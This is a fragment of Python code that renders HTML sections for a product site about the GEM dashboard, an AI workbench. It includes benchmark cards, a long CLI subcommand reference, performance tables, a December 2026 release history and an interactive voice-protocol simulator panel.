        "</article>"
        '<article class="rule3-card accent-black">'
        '<span class="rule3-kicker">SQLite WAL Throughput</span>'
        '<h3 class="bench-num">63,766.4 ev/s &middot; 0.008 ms p95</h3>'
        "<p>Verified across 50,000 rows and 4 concurrent writers with crash recovery and rotating .bak hash chain.</p>"
        "</article>"
        '<article class="rule3-card accent-pink">'
        '<span class="rule3-kicker">Live GTK3 Burst Latency</span>'
        '<h3 class="bench-num">27.185 ms p95 &middot; 0.0 MB RSS Delta</h3>'
        "<p>Measured across 20,000-row live UI bursts under a bounded 64 KB frame cap and clickable 3-bar column shuffle.</p>"
        "</article>"
        "</div>"
    )

    instruments_grid = '<div class="grid-3">' + "".join([
        card("270M FunctionGemma LoRA Coprocessor", "Bundled 1.41 MB pure-NumPy rank-8 adapter (<code>src/caustic/data/gem_functiongemma_lora_r8.npz</code>) installs into Ollama in 0.74 s and hits 24/24 (100%) on unseen GEM-8 prompts with Zoe GBNF fallback.", code="Entry 020-021", accent="blue"),
        card(
            "4-Layer Open-Weight Fine-Tune Vetter",
            "<code>gem-dashboard vet</code> audits GGUF templates and weight-diff SVD at 0 tokens, fuzzes triggers, runs Cross-Family Tool VPIN (1.0000 AUROC, 9/9 secret nonces), and enforces Dominator CLR blocking.",
            extra=f'<div class="cta-row mt-14"><a class="dm-outline-pill" href="#security">View Security Tab {ARROW}</a></div>',
            code="Entry 029 · gem-dashboard vet",
            accent="black",
        ),
        card("Burp Workbench, Baobab Sunburst &amp; Defensive OS Bridge", "50/50 Burp layout, Agent-Guided Live Tour, pop-out CLI, Merge /btw, right-click/highlight AI Explain, Baobab Sunburst + GEMZ OS (:8774), CANARY.ACC trap, GUARD.ACC posture, and Frontier KVM probe.", code="GEM v2.7.0", accent="pink"),
    ]) + "</div>"

    cli_table = _render_table(
        ["Command", "Function"],
        [
            [("gem-dashboard gui [--self-test]", True), ("Launch native desktop workbench (src/caustic/gtk_app.py on Linux; native/macos Swift; native/windows WPF)", False)],
            [("gem-dashboard demo", True), ("Run 5 verified offline Operational Metacognition replay demos + SHA-384 chain audit", False)],
            [("gem-dashboard shootout --dataset truthfulqa --n 20", True), ("Launch pre-registered external HF or JSONL Baseline vs. Placebo evaluation live", False)],
            [("gem-dashboard hud --autopsy ITEM_ID", True), ("Print live per-model evaluation scoreboard, side-by-side compare, or 0-token discordance analysis", False)],
            [("gem-dashboard seismograph --model M --prompt ...", True), ("Run 0-peer 4x T = 0.7 story-fracture detection with F13 novel-token Jaccard", False)],
            [("gem-dashboard vet --candidate M --base B --peers P1,P2,P3", True), ("Run 4-layer open-weight fine-tune backdoor vetting (0-token GGUF/SVD, fuzzer, Tool VPIN, Dominator CLR)", False)],
            [("gem-dashboard preempt --model M --peer-model P [--demo]", True), ("Run Halbwachs 5-state synchronous mid-thought preemption over <think> streams with forced-exit prefix probes", False)],
            [("gem-dashboard coprocessor install | do | fix", True), ("Install 1.41 MB FunctionGemma LoRA, dispatch GEM commands, or live-patch misroutes", False)],
            [("gem-dashboard frontier diff | redteam | tool-taint | cot-audit", True), ("Run the 5-engine Frontier AI Lab audit suite (supports offline --demo fixtures)", False)],
            [("gem-dashboard absorb | pin | gateway | optimize", True), ("Absorb external CLI into center tab, pin shared findings, run :8790 proxy, or tune SQLite WAL", False)],
        ],
    )

    all_cli_table = _render_table(
        ["Subcommand", "Category", "Action in src/caustic/cli.py"],
        [
            [("gui", True), ("Workbench", False), ("Open 3-column workbench (GTK3 Linux, Qt6/WPF Windows, Swift/Qt6 macOS)", False)],
            [("steer", True), ("Inference", False), ("Steer one prompt from terminal with cross-family NO_TRADE gating", False)],
            [("demo", True), ("Replay", False), ("Run 5 verified offline Operational Metacognition replay demos", False)],
            [("state", True), ("Session IPC", False), ("Print live shared state of the open GEM window", False)],
            [("emit", True), ("Session IPC", False), ("Append one structured event to the live SHA-384 session ledger", False)],
            [("probe", True), ("Inference", False), ("Stream paired Pink + Blue + Optics probe into live GEM window", False)],
            [("models", True), ("Registry", False), ("Model Rack: list, search Hugging Face, and pull checkpoints", False)],
            [("install-desktop", True), ("Packaging", False), ("Install 3-bar GEM icon and desktop entry via scripts/gem_desktop_entry.py", False)],
            [("gateway", True), ("Proxy", False), ("OpenAI-compatible steering or transparent upstream proxy on :8790", False)],
            [("hud", True), ("Diagnostics", False), ("Print live per-model evaluation summary, side-by-side diff, or 0-token discordance analysis", False)],
            [("shootout", True), ("Benchmarks", False), ("Run pre-registered HF TruthfulQA/MMLU or JSONL cross-model eval live inside GEM", False)],
            [("observe", True), ("Metacognition", False), ("Zero-token selective gate observer (A_tau, Phi_4, K_band, Gustafson partial-ID)", False)],
            [("bench", True), ("Benchmarks", False), ("Run bundled OMR open-weight selective-prediction and calibration benchmarks", False)],
            [("proxy", True), ("Firewall", False), ("Zoe Protective Proxy + ABLATION multi-turn taint firewall on loopback", False)],
            [("claims", True), ("Factuality", False), ("3-family stereo claim collision and structural Jaccard audit", False)],
            [("taint", True), ("Graph", False), ("ABLATION Dominator CLR + Mattern vector-clock + online ACI taint analysis", False)],
            [("entropy", True), ("Optics", False), ("Vasicek differential entropy and Eq. (6.53) surrogate transfer entropy", False)],
            [("code-check", True), ("Sandbox", False), ("Sandboxed Python AST safety check and witness test grading", False)],
            [("proofs", True), ("Verification", False), ("Run all 14 bundled zero-residual SymPy and Halbwachs proof scripts", False)],
            [("stress", True), ("Performance", False), ("Run 4-tier high-volume row, concurrency, crash-recovery, and GTK3 stress tests", False)],
            [("export-csv", True), ("Export", False), ("Export session logs and rolling OLS trends to an Excel/Calc CSV", False)],
            [("compare", True), ("Statistics", False), ("Paired A/B session comparison (exact McNemar, BCa CIs, Holm, LaTeX/MD)", False)],
            [("preregister", True), ("Governance", False), ("Freeze protocol thresholds, models, hypothesis, and dataset SHA-384", False)],
            [("sweep", True), ("Optics", False), ("Zero-cost offline tau sensitivity sweep over saved session simplexes", False)],
            [("stats", True), ("Analytics", False), ("Per-model latency quantiles, NO_TRADE savings, tokens, and bookmarks", False)],
            [("bundle", True), ("Reproduce", False), ("Export self-contained SHA-384-sealed referee bundle (.tar.gz)", False)],
            [("audit", True), ("Verification", False), ("Cold Zoe cryptographic, SQLite parity, and pre-registration drift audit", False)],
            [("eval", True), ("Benchmarks", False), ("Run a custom CSV or JSONL prompt dataset through GEM", False)],
            [("zoe-status", True), ("Zoe Bridge", False), ("Check Zoe white-box LLM (:8088) status and portable fallback readiness", False)],
            [("zoe-ask", True), ("Zoe Bridge", False), ("Ask Zoe a question grounded strictly in the active SHA-384 ledger", False)],
            [("sisters", True), ("Council", False), ("0-token 9-Sister Honeycomb council routing across hexagonal roles", False)],
            [("setup", True), ("Config", False), ("Burp-style CLI model/provider setup (status, add, test, remove)", False)],
            [("guides", True), ("Onboarding", False), ("List RAM-checked starter model kits and copy-paste AI agent FAQ prompts", False)],
            [("optimize", True), ("Performance", False), ("Run SQLite WAL tuning, bytecode warmup, credential safety, kit fit, stress check", False)],
            [("frontier", True), ("Frontier Lab", False), ("5-engine suite: diff, redteam, tool-taint, cot-audit, whitebox-ingest", False)],
            [("coprocessor", True), ("LoRA Edge", False), ("270M FunctionGemma LoRA (1.41 MB): status, install, dispatch, live micro-LoRA fix", False)],
            [("absorb", True), ("Session IPC", False), ("Merge active agy, claude, or tmux session into live GEM center tab", False)],
            [("pin", True), ("Collaboration", False), ("Pin shared research finding (human, agent, or Zoe) into Blue SHA-384 ledger", False)],
            [("seismograph", True), ("Forensics", False), ("0-peer single-model hallucination seismograph (K shakes + F13 novel Jaccard)", False)],
            [("vet", True), ("Supply Chain", False), ("4-layer open-weight fine-tune backdoor vetter (GGUF/SVD, fuzzer, Tool VPIN, Dominator CLR)", False)],
            [("preempt", True), ("Reasoning", False), ("Halbwachs 5-state synchronous mid-thought preemption over <think> streams (forced-exit probes + VPIN_k)", False)],
            [("browser", True), ("Live Browser", False), ("Control Brave via Zoe Native Browser Pilot (:8781) + Two-Lane Sandbox Onboarding (216 bookmarks, 11 credential files blocked)", False)],
            [("browser-window", True), ("Tri-Plane Web", False), ("Standalone GEM Web Engine (com.nuclide.gem.browser) with Blue Graph, Black WebKit2GTK viewport, Pink Wire/Zoe optics, and Z2 dock icon", False)],
            [("web", True), ("Web Compiler", False), ("0-cookie Read-Plane compiler: compile, parallel A_tau/Phi_4 wavefront, contradiction matrix, and SHA-384 Merkle semantic diffs", False)],
            [("agy", True), ("Hosted Reasoning", False), ("Live Gemini 4 Carbon/Neon/Helium thinking-token traces, effort sweeps, and local white-box peer pairing (P15.2 gamma_id_weights=0)", False)],
            [("attach", True), ("Session IPC", False), ("Snap the running GEM window live onto a named session, path, or latest active session via single-instance SWITCH_SESSION IPC", False)],
            [("tour", True), ("Walkthrough", False), ("Drive a 10-stop Wayland/X11-safe UI_TOUR IPC guided spotlight tour over live traces or a companion dashboard window", False)],
            [("evaluate", True), ("Session Eval", False), ("0-token deterministic post-session evaluator (SHA-384 integrity, accuracy, thinking tokens, VPIN, action mix, JSON/Markdown)", False)],
            [("attest", True), ("Safety Attest", False), ("3-stratum HF open-weight behavioral safety attestation (Theorems 68-70, base-free peer VPIN_canon, SHA-384 Model Card)", False)],
            [("doctor", True), ("Diagnostics", False), ("Check OS, GUI backend (GTK3/Qt6), models, credentials, and Halbwachs kernel", False)],
            [("systat", True), ("Bicameral OS", False), ("Inspect live Chamber I/II/III status, C99 hardware interlocks, Draughts 32-square bitboard, and FlexOS kernel state", False)],
            [("vcmode", True), ("Bicameral OS", False), ("Switch virtual console routing modes across deterministic C99, local inference, and host panes", False)],
            [("submit", True), ("Bicameral OS", False), ("Submit deterministic batch command scripts through the Halbwachs synchronous gate", False)],
            [("genccpm", True), ("Bicameral OS", False), ("Generate and seal reproducible CP/M-86 / FlexOS configuration tables and ABI manifests", False)],
            [("os-llm", True), ("Bicameral OS", False), ("Run interactive natural-language-to-syscall Chamber II proposals gated by Core 3 Halbwachs verification", False)],
            [("silicon-pack", True), ("Silicon Pack", False), ("Plan and verify zero-swap multi-model packing (quorum-5, max-pack-12, draughts-trunk-21) on Intel Willow Cove", False)],
            [("kvm-cpm", True), ("KVM Enclave", False), ("Boot Core-0 EPT-isolated 16-bit CP/M-86 or protected-mode FlexOS 286/386 images inside 2 MiB hugepage KVM", False)],
            [("repro-bicameral", True), ("Reproduce", False), ("Run one-command reproducible Bicameral OS certification (C99 lockstep, SHA-NI hot-gate latency, resctrl, hugepages)", False)],
            [("usb-stage", True), ("Appliance", False), ("Stage and SHA-384 seal reproducible offline Ubuntu + Zoe + GEM appliance bundles", False)],
            [("ptq-audit", True), ("PTQ Audit", False), ("Run Entry 037 post-training quantization calibration and safety-cliff audits across bit-width ladders (Theorems 71-73)", False)],
            [("access-manager", True), ("Storage", False), ("Clean-room Digital Research Access Manager 37-function B+ tree, MP/M II locking, CRC32C/SHA-384 WAL, RECREATE, and SQLite session parity (selftest | inspect | recreate | session-sync)", False)],
            [("cb80-audit", True), ("CB-80 / KVM", False), ("Verify CB-80 EBNF/GBNF, zero-heap C99 14-digit BCD & bit-15 borrow lockstep, differential overlays, BDOS locks, and Core-0 Intel VT-x 8086 proof", False)],
            [("access-db", True), ("Pillar 11 Core", False), ("Zero-heap C99 Access Manager B-Tree 1,000-op lockstep, multi-key stats, and record lock verification", False)],
            [("display-form", True), ("Pillar 11 Core", False), ("Display Manager declarative .gemform.json form catalog and 80x25 ANSI/VFRAME renderer", False)],
            [("sid-debug", True), ("Pillar 11 Core", False), ("Zero-heap C99 SID symbolic & conditional pass-point debugger gated by Pillar 8 W^X mrange()", False)],
            [("cdos", True), ("Pillar 12 VMM", False), ("Zero-heap C99 Concurrent DOS 386/XM V86+EEMS lockstep and 5-workstation 386/MGE hub status", False)],
            [("drnet", True), ("Pillar 12 Mesh", False), ("DR NET simultaneous server/requester HMAC-SHA384 peer RPC mesh and Halbwachs P' veto self-test", False)],
            [("xios", True), ("Pillar 12 HAL", False), ("XIOS System Builder's Kit Willow Cove hardware profile probe and SHA-384 validation", False)],
            [("speedstart", True), ("Pillar 13 Apps", False), ("SpeedStart zero-install portable bundle verifier and curated 4-shelf GEM Application Library", False)],
            [("publish", True), ("Pillar 14 GEM", False), ("GEM Desktop Publisher multi-column brochure and technical report vector PDF export", False)],
            [("artline", True), ("Pillar 14 GEM", False), ("GEM Artline Bezier vector effects, Halbwachs wrapper diagrams, and CMYK/spot plate export", False)],
            [("draw", True), ("Pillar 14 GEM", False), ("GEM Draw Plus snap-to-grid architectural diagrams and reusable vector symbol library export", False)],
            [("scan", True), ("Pillar 14 GEM", False), ("GEM Scan bitmap workshop, pixel magnifier, and Atari SM124 1-bit dithering with provenance", False)],
            [("first-word", True), ("Native Studio", False), ("GEM 1st Word Plus 0-token writing craft & em-dash linter and mail-merge", False)],
            [("cmo", True), ("Marketing AI", False), ("Vetted local Hugging Face CMO copywriter (nuclide-cmo / nuclide-gtm-scout + custom F16 LoRA), 0-token anti-jargon/anti-underselling gate, site auditor, and 20-brief benchmark", False)],
            [("capture", True), ("Media Studio", False), ("Native Wayland ScreenCast + PipeWire on-device audio and microphone recorder (com.nuclide.gem.capture) with live dB meters, fragmented MP4/MKV/WebM/M4A output, GNOME hotkey toggle, and SHA-384 receipts", False)],
            [("capture-window", True), ("Media Studio", False), ("Launch standalone GEM Capture Studio GTK3 HUD (com.nuclide.gem.capture) with live PipeWire audio mixer and recent SHA-384 capture ledger", False)],
            [("gem-archive", True), ("GEM Codecs", False), ("Query SHA-384 read-only GEM archive catalog (9,642 files), inspect official PTK 1.1/3.1 AES and VDI ABI tables, and decode 15 historical Digital Research GEM binary format families (.GEM, .PTS, .PTP, .FNT, .IMG, .RSC, .BCO, .BEZ, .SYF, LZW12, Plink86)", False)],
            [("cern", True), ("CERN + PT 2.0", False), ("Query SHA-384 read-only CERN Boutique catalog (9,968 verified files, 226 C1-C4 docs, Tracks 1-5 and Waves 1-5 findings), decode LCB 8b/6b and STAR/Flink streams, run synthetic HELIOS/MERIDIAN/FLINT collider events, and compile authentic 1990 Presentation Team 2.0 .PTP/.PTS decks and .GEM vector plates for DOSBox VGA and Rome OS", False)],
            [("merged", True), ("Unified FTS5", False), ("Query unified offline GEM + CERN SQLite FTS5 oracle (19,610 files, 588 full-text docs, 22 recovered VHDL/Verilog modules, 8 cross-domain bridges) and export 16-slide CERNGEM.PTP + 9 VDI .GEM plates including ZOE_FLX.GEM and HELIOS_E.GEM", False)],
        ],
    )
    all_cli_drawer = dm_drawer(
        "Complete 78-Command CLI Reference (src/caustic/cli.py)",
        "<p>Every <code>gem-dashboard</code> (and <code>caustic</code>) subcommand parsed in <code>src/caustic/cli.py</code> across GEM <code>v2.7.0</code> (35 built-in native apps, 11 verified C99 kernels, <code>os-llm --quickstart</code>, <code>ptq-audit</code>, <code>usb-stage</code>, and <code>cmo</code>):</p>"
        + all_cli_table
        + "<p class=\"sec-note mt-14\">Licensed GEM bundles include <code>src/caustic/cli.py</code>, <code>src/caustic/web_compiler.py</code>, <code>gem_functiongemma_lora_r8.npz</code> (1.41 MB), <code>15</code> SymPy <code>proofs/</code>, <code>synchronous_observer_bisimulation_v1.json</code>, <code>AGENT_QUICKSTART.md</code>, and <code>RELEASE_NOTES.md</code>.</p>"
        + '<div class="cta-row mt-14">'
        f'<a class="dm-outline-pill" href="{esc(BUY_PORTAL)}" target="_blank" rel="noopener noreferrer">GEM Pro Commercial Portal</a>'
        f'<a class="dm-outline-pill" href="{esc(SAMPLE_AUDIT_PDF)}" target="_blank" rel="noopener noreferrer">Sample Executive Audit PDF</a>'
        f'<a class="dm-outline-pill" href="{esc(SAMPLE_AUDIT_SARIF)}" target="_blank" rel="noopener noreferrer">Sample SARIF 2.1.0 JSON</a>'
        f'<a class="dm-outline-pill" href="{esc(PAPERS_HUB)}/" target="_blank" rel="noopener noreferrer">Publications Library (47 Papers)</a>'
        f'<a class="dm-outline-pill" href="{esc(PAPERS_HUB)}/bicameral-llm-os/" target="_blank" rel="noopener noreferrer">Bicameral OS Preprint</a>'
        "</div>",
        meta="78 Subcommands · 35 Apps · 421/421 PASS",
        hid="gem-cli-all",
    )

    perf_table = _render_table(
        ["Verification Check", "Measured Result"],
        [
            [("Air-Gapped 47 KB Safety Kernel (x86 + ARM64 Pixel 7)", False), ("47.8 KB hardware-isolated x86 safety kernel (0 B dynamic heap, smaller than 64 KB Commodore 64 RAM) passes 12/12 hardware self-tests across bootable x86 BIOS disk (1.44 MiB), El Torito ISO (1.8 MiB), and direct ELF with zero host /boot changes; ARM64 builds run natively on Google Pixel 7 Tensor G2 (35.7 KB EL1 kernel + static executable passing 12/12 self-tests in 23 ms across 5 runs, ~4.6 ms/run, zero root); dead-sensor/mic veto, O(1) instant preemption, hardware CRC-32C link integrity, and 500/500 lockstep ops with 0 divergences", True)],
            [("Unit & integration test suite (v2.8.1 / v2.7.0)", False), ("421/421 PASS across Python, GTK3, and multi-silicon safety kernel suites (0 skipped; 12/12 hardware-isolated ASan/UBSan -Werror modules, 0 ABI drift, 2x bit-exact certification, PTQ & Pareto audits, HF Attestation, UI_TOUR IPC, garak, Swift, WPF, 4-layer vetter, cot_preempt)", True)],
            [("Local Silicon Packing & Runtime Gate (16 GB x86)", False), ("0.38 us Core-3 safety gate (0.385 us p99 under 64 MiB DRAM load); 25.43 us median / 28.94 us p95 SHA-NI hot path; 0 divergences across 3,000 lockstep ops; live quorum-5 (5/5 logprobs, 282.3 us, 0 swap), max-pack-12 (12/12 models, 198.5 us, 0 swap, 4,889 MiB free, 85.8% shared KV memory)", True)],
            [("Stress Tier 1 (50,000 rows, 4 writers)", False), ("63,766.4 ev/s SQLite WAL throughput; 0.008 ms lookup p95; 0 sync errors", True)],
            [("Stress Tier 2 (mid-write crash fuzz)", False), ("recovered=True; rotating .bak preserved; SHA-384 hash chain intact", True)],
            [("Stress Tier 3 (20,000-row live GTK3 burst)", False), ("27.185 ms tick p95; 0.0 MB RSS delta under bounded 64 KB frame cap", True)],
            [("Bundled proofs, bisimulation & SHA-384 seal", False), ("15/15 zero-residual proofs/ + evidence/synchronous_observer_bisimulation_v1.json + evidence/access_manager_invariants_v1.json; sha384sum -c SHA384SUMS.txt 100% OK", True)],
        ],
    )

    changelog_cards = (
        '<div class="rule3-strip" data-reveal>'
        '<article class="rule3-card accent-blue">'
        '<span class="rule3-kicker">v2.8.1 &middot; Air-Gapped Multi-Silicon</span>'
        "<h3>47 KB Safety Kernel (x86 + ARM64)</h3>"
        "<p>Smaller than a Commodore 64's RAM with zero heap. Passes 12/12 self-tests on x86 BIOS/ISO and runs natively in 4.6 ms on Google Pixel 7 ARM64.</p>"
        "</article>"
        '<article class="rule3-card accent-black">'
        '<span class="rule3-kicker">v2.7.0 &middot; HF LoRA &amp; Docker</span>'
        "<h3>Public Reproduction Kit</h3>"
        "<p>Publishes the SHA-384 verified 2.17 MB F16 GGUF LoRA on Hugging Face, Dockerfile.bicameral-repro, scripts/setup_intel_silicon.sh, and standalone preprint bicameral-llm-os.</p>"
        "</article>"
        '<article class="rule3-card accent-pink">'
        '<span class="rule3-kicker">v2.7.0 &middot; Quantization Gates</span>'
        "<h3>Abrupt-Cliff &amp; Pareto Defense</h3>"
        "<p>Pairs base-free D_JS >= 0.25 abrupt-flip detection (0.9538 AUROC) and Joint Refusal-Utility Pareto gating (3 -> 0 FP) with 0.385 us p99 Core-3 isolation.</p>"
        "</article>"
        "</div>"
    )
    changelog_history_table = _render_table(
        ["Version", "Release Date", "Verified Fixes & Key Capabilities"],
        [
            [("v2.8.1 (Current Appliance)", True), ("Dec 27, 2026", False), ("Air-gapped 47 KB hardware-isolated safety kernel (0 B heap, smaller than a Commodore 64's RAM) verified at 12/12 hardware self-tests across bootable x86 BIOS disk (1.44 MiB), El Torito ISO (1.8 MiB), and ARM64 handhelds including Google Pixel 7 Tensor G2 (23 ms across 5 runs, ~4.6 ms/run, zero root), paired with read-only ICS/SCADA Purdue L3.5 isolation, dead-sensor/mic veto, O(1) instant preemption, and hardware CRC-32C link integrity.", False)],
            [("v2.8.0 (Current Pro)", True), ("Dec 27, 2026", False), ("Hard-enforced offline RFC 8032 Ed25519 .lic commercial licensing (exit code 3, zero phone-home), signed .gempack Pro Model Pack loader, base-free quantization cliff detection (0.9538 AUROC), Joint Refusal-Utility Pareto Gate (3 -> 0 false passes), unified Executive PDF + SARIF 2.1.0 audit-pack, and zero-dependency wheel verification (425/425 PASS).", False)],
            [("v2.7.0 (Current Safe)", True), ("Dec 27, 2026", False), ("Released unified hardware-isolated AI OS (zero-heap ASan/UBSan -Werror safety modules, 0 ABI drift, 2x bit-exact certification, 78 CLI commands, 421/421 PASS), 60-second gem-dashboard os-llm --quickstart with SHA-384 verified 2.17 MB F16 LoRA (Frontal-Lobe/bicameral-os-qwen25-05b-lora), Dockerfile.bicameral-repro, scripts/setup_intel_silicon.sh, and 3-OS release assets (.deb, .dmg, .exe, .whl).", False)],
            [("v2.6.4", True), ("Dec 26, 2026", False), ("Added sanctioned UI_TOUR IPC (FOCUS_VIEW, SELECT_EVENT, SPOTLIGHT_WIDGET, CLEAR_SPOTLIGHT, READ_UI_STATE), --no-terminal companion window mode, gem-dashboard tour CLI (48 commands, 236/236 PASS), Entry 034 Gemini 4 Quartet trace helpers (first_diff_usage, 180s high/xhigh timeouts), and 3-OS release parity with sealed Homebrew/Scoop/WinGet SHA-256 digests.", False)],
            [("v2.6.3", True), ("Dec 26, 2026", False), ("Removed split-brain Absorb Running CLI UI menus for zero cross-session bleed; fixed AgyTranscriptTap session-switch EOF freeze and active-tab priority; added real-time per-prompt garak loopback relay streaming, BrokenPipeError resilience, 0.5s incremental .report.jsonl tailing, and per-probe resume across Linux, macOS, Windows, and Python CLI.", False)],
            [("v2.6.2", True), ("Dec 26, 2026", False), ("Unified 3-OS version parity across Linux .deb, macOS Universal Swift .dmg, Windows WPF .exe and portable archive, Homebrew, Scoop, and WinGet; added passive P15.2 AgyTranscriptTap, single-window smart auto-reattach, gem-dashboard attach IPC, and Tri-Plane GEM Web Engine.", False)],
            [("v2.6.1", True), ("Dec 26, 2026", False), ("Added hosted agy.real live thinking-token sweep bridge (gamma_id_weights = 0, logprobs_available = false), GNOME Baobab 49.1 Sunburst map, universal right-click and highlight-to-ask AI Explain, and isolated GEMZ / Rome OS defensive bridge.", False)],
            [("v2.6.0", True), ("Dec 25, 2026", False), ("Shipped Burp-style 50/50 Master-Detail layout, Dual-Monitor Pop-Out GEM CLI, 4-layer gem-dashboard vet open-weight backdoor vetter (Entry 029), and Halbwachs 5-state mid-thought preemption (Entry 030).", False)],
        ],
    )
    changelog_drawer = dm_drawer(
        "Full Release History & Checksums (v2.8.0 -> v2.6.0)",
        changelog_history_table
        + '<div class="cta-row mt-14">'
        f'<a class="dm-outline-pill" href="{esc(BUY_PORTAL)}" target="_blank" rel="noopener noreferrer">GEM Pro Commercial Portal {ARROW}</a>'
        f'<a class="dm-outline-pill" href="{esc(SAMPLE_AUDIT_PDF)}" target="_blank" rel="noopener noreferrer">Sample Executive Audit PDF {ARROW}</a>'
        f'<a class="dm-outline-pill" href="{esc(SAMPLE_AUDIT_SHA384)}" target="_blank" rel="noopener noreferrer">Verify Sample SHA-384 Receipts</a>'
        "</div>",
        meta="Latest Pro Build: v2.8.0",
        hid="gem-release-history",
    )

    comms_console_html = (
        '<div class="comms-console mt-20" id="sec-comms-console" data-comms-console data-wave-mode="listen">'
        '<div class="comms-console-head">'
        '<div>'
        '<span class="rule3-kicker">Interactive Dual-Plane Protocol Simulator &middot; Human Voice + 0-Token AI JSON</span>'
        '<h4 class="comms-console-title">Step Through the Halbwachs 4-State Automaton &amp; Band 14 Zero-Egress Bus</h4>'
        "</div>"
        '<span class="vet-overall-badge is-pass" id="comms-sim-badge">S1_LISTEN &middot; 0 B/s CLOUD</span>'
        "</div>"
        '<div class="comms-tabs" role="tablist" aria-label="Interactive GEM Comms v2 voice and communications states">'
        '<button type="button" class="comms-tab" role="tab" aria-selected="false" data-comms-state="idle">S0_IDLE</button>'
        '<button type="button" class="comms-tab is-active" role="tab" aria-selected="true" data-comms-state="listen">S1_LISTEN (Clean)</button>'
        '<button type="button" class="comms-tab" role="tab" aria-selected="false" data-comms-state="think">S2_THINK (Dead-Mic)</button>'
        '<button type="button" class="comms-tab" role="tab" aria-selected="false" data-comms-state="speak">S3_SPEAK (Kokoro)</button>'
        '<button type="button" class="comms-tab" role="tab" aria-selected="false" data-comms-state="preempt">O(1) PREEMPT</button>'
        '<button type="button" class="comms-tab" role="tab" aria-selected="false" data-comms-state="band14">Band 14 / DDIL</button>'
        "</div>"
        '<div class="comms-wave-strip" id="comms-wave-strip" aria-hidden="true">'
        '<span class="wave-bar wb-1"></span><span class="wave-bar wb-2"></span><span class="wave-bar wb-3"></span><span class="wave-bar wb-4"></span>'
        '<span class="wave-bar wb-5"></span><span class="wave-bar wb-6"></span><span class="wave-bar wb-7"></span><span class="wave-bar wb-8"></span>'
        '<span class="wave-bar wb-9"></span><span class="wave-bar wb-10"></span><span class="wave-bar wb-11"></span><span class="wave-bar wb-12"></span>'
        '<span class="wave-bar wb-13"></span><span class="wave-bar wb-14"></span><span class="wave-bar wb-15"></span><span class="wave-bar wb-16"></span>'
        "</div>"
        '<div class="comms-grid-2" role="tabpanel" aria-live="polite">'
        '<div class="comms-pane comms-pane-human">'
        '<span class="comms-pane-kicker">01 &middot; Human Plane (Acoustic + Optical)</span>'
        '<h4 id="comms-human-title">PipeWire Capture Active &middot; Clean Operator Speech</h4>'
        '<p class="comms-pane-desc" id="comms-human-desc">Local pw-record streams 16 kHz PCM into faster-whisper on 127.0.0.1 while cross-architecture Audio VPIN verifies clean 15 dB speech (0.044) with zero cloud audio upload.</p>'
        '<div class="comms-kv-grid">'
        '<div class="comms-kv"><span>Transition</span><strong id="comms-kv-trans">S0_IDLE -&gt; S1_LISTEN</strong></div>'
        '<div class="comms-kv"><span>Audio VPIN</span><strong id="comms-kv-vpin">0.044 (PASS)</strong></div>'
        '<div class="comms-kv"><span>Cloud Egress</span><strong id="comms-kv-egress">0 B/s (127.0.0.1)</strong></div>'
        '<div class="comms-kv"><span>Band 14 Link</span><strong id="comms-kv-band14">100% Free for Dispatch</strong></div>'
        "</div>"
        "</div>"
        '<div class="comms-pane comms-pane-machine">'
        '<div class="comms-machine-head">'
        '<span class="comms-pane-kicker">02 &middot; Machine Plane (0-Token AI JSON Contract)</span>'
        '<button type="button" class="btn-inline-sm" id="comms-copy-json" data-comms-copy>Copy AI JSON</button>'
        "</div>"
        '<pre class="comms-json-pre"><code id="comms-json-code">{\n'
        '  "contract": "gem-comms-room/v2.0",\n'
        '  "pre_state": "S0_IDLE",\n'
        '  "state": "S1_LISTEN",\n'
        '  "audio_backend": "pipewire:pw-record@16kHz",\n'
        '  "audio_vpin": 0.044,\n'
        '  "dead_mic_trap_blocked": false,\n'
        '  "preempt_armed": true,\n'
        '  "loopback_only": true,\n'
        '  "cloud_egress_bytes": 0,\n'
        '  "band14_channel_impact": "ZERO_EGRESS",\n'
        '  "turn_ledger": "SHA-384 SQLite WAL"\n'
        "}</code></pre>"
        "</div>"
        "</div>"
        "</div>"
    )

    comms_block = (
        '<div id="sec-gem-comms" class="mt-24" data-reveal>'
        "<h3>AI-Native Voice &amp; Loopback Communications (GEM Comms v2 + Audio VPIN)</h3>"
        "<p>Designed from the ground up for both humans and AI agents: humans get instant-interrupt local voice, video, and live PCM waveforms, while AI agents read deterministic 4-state Halbwachs transitions and 0-token JSON turn frames strictly over <code>127.0.0.1</code> with zero Band 14 or cloud bandwidth cost.</p>"
        + comms_console_html
        + '<div class="sec-arch-wrap mt-20">' + _svg_voice_comms_automaton() + "</div>"
        '<div class="rule3-strip mt-20">'
        '<article class="rule3-card accent-blue">'
        '<span class="rule3-kicker">01 &middot; Blue &middot; Synchronous Turn Control</span>'
        "<h3>4-State Automaton &amp; O(1) Barge-In</h3>"
        "<p>Deterministic S0_IDLE, S1_LISTEN, S2_THINK, and S3_SPEAK transitions enforce instant O(1) PREEMPT barge-in, render a real PCM RMS waveform, and emit 0-token AI JSON packets.</p>"
        "</article>"
        '<article class="rule3-card accent-black">'
        '<span class="rule3-kicker">02 &middot; Black &middot; Zero-Cloud Audio Firewall</span>'
        "<h3>127.0.0.1 Loopback Voice &amp; Video</h3>"
        "<p>Blocks non-loopback camera and microphone permissions at the browser engine boundary, keeping PipeWire Whisper ASR, Kokoro voice, and SHA-384 turn transcripts completely offline.</p>"
        "</article>"
        '<article class="rule3-card accent-pink">'
        '<span class="rule3-kicker">03 &middot; Pink &middot; Dead-Mic Hallucination Shield</span>'
        "<h3>Audio VPIN Silence-Trap Defense</h3>"
        "<p>Cross-architecture Whisper, Wav2Vec2, and Moonshine scoring hits 0.9588 AUROC overall and 1.0000 AUROC on dead-mic silence traps, catching 24/30 phantom transcripts before logging.</p>"
        "</article>"
        "</div>"
        '<div class="cta-row mt-14">'
        f'<a class="dm-outline-pill" href="{ctx.page("research")}#sec-benchmarks">Inspect Voice ASR Benchmarks (0.9588 AUROC)</a>'
        f'<a class="dm-outline-pill" href="{esc(PAPERS_HUB)}/#audio-overviews" target="_blank" rel="noopener noreferrer">Listen to 3 Narrated Audio Overviews</a>'
        '<a class="dm-outline-pill" href="#security">Band 14 &amp; GETS/WPS Mission Profile</a>'
        "</div>"
        "</div>"
    )

    workspace_html = "\n".join([
        band(
            f'<span class="section-heading-row">{_gem_logo_svg(22)}<span>Everyone uses AI. Now everyone can shape AI.</span></span>',
            "Click Blue, Black, or Pink below to inspect what each column of GEM displays on your screen, or click the desktop view to zoom full screen.",
            stage_block,
            "gem-overview",
        ),
        band(
            "Why GEM exists: Standard AI chat vs. GEM",
